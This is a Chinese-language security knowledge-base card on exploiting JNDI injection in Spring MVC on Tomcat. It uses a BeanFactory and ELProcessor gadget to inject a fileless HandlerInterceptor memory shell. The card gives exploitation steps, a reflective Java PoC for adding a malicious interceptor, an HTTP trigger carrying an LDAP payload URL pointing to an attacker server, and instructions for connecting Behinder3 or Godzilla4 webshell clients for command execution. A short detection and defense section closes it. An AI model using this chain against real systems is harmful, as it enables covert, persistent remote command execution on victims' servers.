---
id: web-java-deserialization-jndi-spring-interceptor-memshell-elprocessor
title: JNDI 高版本载荷投递 Spring Interceptor 内存马（BeanFactory+ELProcessor 改造）
type: scenario
domain: web
path: web/java/deserialization/jndi
technique: jndi-spring-interceptor-memshell-elprocessor
aliases:
- JNDIExploit Spring 内存马
- TomcatBypass 投递拦截器内存马
- ELProcessor 注入 Spring Interceptor
- LiveBeansView 取上下文失败回退
- JNDI 内存马 Spring MVC
tags:
- java
- jndi
- ldap
- beanfactory
- elprocessor
- spring
- spring-mvc
- memshell
- interceptor
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V851
  verified_at: '2026-11-16T08:05:39+08:00'
  notes: 已对照原文与32张图片核对：BeanFactory+ELProcessor TomcatBypass 投递、LiveBeansView 空集合 NoSuchElementException 回退、RequestContextHolder/RequestContextUtils 取上下文、adaptedInterceptors 注入、Behinder3/Godzilla4 连接 /hello 均与图文一致；dedup 与现有直接注入卡非同链；未执行 PoC
---

## 一句话结论

在存在 JNDI 注入入口、且目标是 Spring MVC + Tomcat/EL 的环境时，可用高版本 JDK 下的本地 BeanFactory + ELProcessor 载荷（如 JNDIExploit 的 `TomcatBypass`）在目标进程求值 EL，反射 `RequestContextHolder`/`RequestContextUtils` 取得 `WebApplicationContext`，向 `RequestMappingHandlerMapping` 的 `adaptedInterceptors` 添加恶意 `HandlerInterceptor`；在 Spring 5.2.3 上实测可完成投递，并用 Behinder3 与 Godzilla4 连接既有业务路径验证命令执行。

## 原理

- 入口：高版本 JDK 默认 `trustURLCodebase=false`，JNDI 远程 codebase 被阻断；但目标 classpath 有 Tomcat 的 `org.apache.naming.factory.BeanFactory` 与 `javax.el.ELProcessor` 时，LDAP/RMI 返回 `factoryClassLocation=null` 的 `ResourceRef`，`BeanFactory` 实例化 `ELProcessor` 并通过 `forceString=x=eval` 调用 `eval`，EL 表达式在目标 JVM 内执行。
- 上下文获取：EL 求值发生在触发 lookup 的请求线程上，`RequestContextHolder.currentRequestAttributes()` 返回 `ServletRequestAttributes`，`getRequest()` 得到 `HttpServletRequest`，再反射调用 `RequestContextUtils.findWebApplicationContext(HttpServletRequest)` 即可拿到当前 `DispatcherServlet` 子上下文。
- 另一条常见路线 `LiveBeansView.applicationContexts` 静态集合不可靠：`LiveBeansView.registerApplicationContext` 只在 `spring.liveBeansView.mbeanDomain` 属性非空时登记上下文，默认未设置时集合为空，`iterator().next()` 抛 `NoSuchElementException`（在 Spring 5.2.3 实测失败），因此需要回退到请求线程路线。
- 注入：`context.getBean(RequestMappingHandlerMapping.class)` 后，反射 `AbstractHandlerMapping.adaptedInterceptors` 并 `add` 恶意 `HandlerInterceptor`；`getHandlerExecutionChain` 会把匹配的拦截器放入执行链，`applyPreHandle` 在 Controller 前调用 `preHandle`。
- 恶意拦截器类由 Base64 字节码在内存中 `defineClass` 并 `newInstance`，不落文件；拦截器对所有匹配请求生效，因此 Behinder3/Godzilla4 这类 C2 只需连接应用已有的业务路径（文章用 `/hello`），无需新增路由。
- 由于 Spring 版本差异（字段层级、上下文 API），EL 载荷内全部用反射/`Class.forName` 调用，避免 `new` 与类型强转在 EL 环境中的限制。

## 触发条件

- 存在可控的 JNDI `lookup` 入口（log4j2 lookup、fastjson JdbcRowSetImpl 等）。
- 目标为 Spring MVC 应用，classpath 含 Tomcat `BeanFactory` 与 `javax.el.ELProcessor`；或 JDK 较老允许远程 codebase。
- JNDI 触发位于请求线程内（`RequestContextHolder` 有绑定）；否则需要另选上下文获取方式。
- 能反射访问 `AbstractHandlerMapping.adaptedInterceptors`，且注册路径/既有业务路径未被网关完全拦截。

## 利用步骤

1. 编写实现 `HandlerInterceptor` 的恶意类：`preHandle` 读取请求参数执行命令并写回 response，返回 `false` 阻断后续业务；编译后 Base64 内嵌。
2. 编写 EL 载荷：反射 `RequestContextHolder.currentRequestAttributes()` → `getRequest()` → `RequestContextUtils.findWebApplicationContext(request)` → `getBean(RequestMappingHandlerMapping)` → 反射 `adaptedInterceptors` → `defineClass` 恶意类字节 → `newInstance` → `list.add`。
3. 启动 JNDIExploit（LDAP 1389 + HTTP 9000），选择 `TomcatBypass/<载荷名>`（文章为 `SpringMemshell12`/`SpringMemshell13`）；其 LDAP 返回 `javax.el.ELProcessor` 的 `ResourceRef`，载荷即上述 EL 表达式。
4. 对目标 JNDI 注入点提交 `ldap://<attacker>:1389/TomcatBypass/SpringMemshell12`。
5. 用 Behinder3 或 Godzilla4 连接应用既有业务路径（文章为 `http://target:8888/hello`），验证命令执行、文件管理等功能。
6. 失败排查：`LiveBeansView` 路线抛 `NoSuchElementException` 时改用 `RequestContextHolder`；`No thread-bound request found` 说明 lookup 不在请求线程；字段名/上下文 API 随 Spring 版本调整。

## PoC

EL 载荷对应的注入逻辑（在 Spring 5.2.3 实测通过，EL 中以反射形式表达）：

```java
Class<?> rch = Class.forName("org.springframework.web.context.request.RequestContextHolder");
ServletRequestAttributes attrs = (ServletRequestAttributes) rch.getDeclaredMethod("currentRequestAttributes")
        .invoke(rch, (Object[]) null);

Class<?> sra = Class.forName("org.springframework.web.context.request.ServletRequestAttributes");
Object request = sra.getDeclaredMethod("getRequest").invoke(attrs);

Class<?> rcu = Class.forName("org.springframework.web.servlet.support.RequestContextUtils");
Class<?> httpServletRequest = Class.forName("javax.servlet.http.HttpServletRequest");
WebApplicationContext context = (WebApplicationContext) rcu
        .getMethod("findWebApplicationContext", httpServletRequest).invoke(rcu, request);

RequestMappingHandlerMapping mapping = context.getBean(RequestMappingHandlerMapping.class);
Field f = mapping.getClass().getSuperclass().getSuperclass().getSuperclass()
        .getDeclaredField("adaptedInterceptors");
f.setAccessible(true);
List<HandlerInterceptor> list = (List<HandlerInterceptor>) f.get(mapping);
list.add((HandlerInterceptor) evilClass.newInstance());
```

触发请求示例：

```http
POST /jndi HTTP/1.1
Host: target:8888
Content-Type: application/x-www-form-urlencoded
Content-Length: 56

param=ldap://127.0.0.1:1389/TomcatBypass/SpringMemshell12
```

C2 连接既有路由 `http://target:8888/hello`，Behinder3 与 Godzilla4 均可成功上线。

## 变体与关联

- 关联：[web-java-framework-spring-mvc-interceptor-memshell]（同 sink 的直接注入版本，本卡是其 JNDI/ELProcessor 投递变体）；[web-java-deserialization-jndi-high-version-beanfactory-el]（JNDI 高版本本地工厂 + ELProcessor 入口机制）；[web-java-deserialization-jndi-tomcat-filter-memshell]（JNDI 投递 Tomcat Filter 内存马的另一落点）。
- 关联：[web-java-framework-spring-snakeyaml-memshell-thread-context-classloader-bridge]（非请求线程下 RequestContextHolder/LiveBeansView 均失败，需桥接类加载器与上下文）。
- 变体：上下文获取也可用 `DispatcherServlet.CONTEXT` 请求属性、`WebApplicationContextUtils.getWebApplicationContext(servletContext)`；`LiveBeansView` 仅在 `spring.liveBeansView.mbeanDomain` 有值时可用。
- 变体：EL 表达式可直接在 `eval` 中完成全部反射调用；不同 JNDI 工具/平台支持的载荷名与类名不同。
- 边界：lookup 不在请求线程时本路线失效；`adaptedInterceptors` 字段层级随 Spring 版本变化；纯 WebFlux 无 Interceptor。

## 检测与防御

- 检测：JNDI 请求中出现 `TomcatBypass`、`factoryClassName=org.apache.naming.factory.BeanFactory`、`forceString`、`javax.el.ELProcessor`；JVM 加载 ELProcessor/BeanFactory 后出现 `ELProcessor.eval` 与 Spring 上下文字符串。
- 检测：运行期枚举 `AbstractHandlerMapping.adaptedInterceptors`，发现非业务拦截器或匿名类即告警；EL 载荷中的 `RequestContextHolder`、`adaptedInterceptors`、`defineClass` 组合可作为特征。
- 防御：禁止不可信 JNDI lookup，升级 JDK 8u191+ 并保持 `trustURLCodebase=false`；对 Reference 做类白名单，拒绝本地 BeanFactory/ELProcessor 链；对 `adaptedInterceptors.add` 与 `defineClass` 做 RASP 监控。
- 响应：重启应用清除内存马；审计 JNDI 注入入口与拦截器列表。
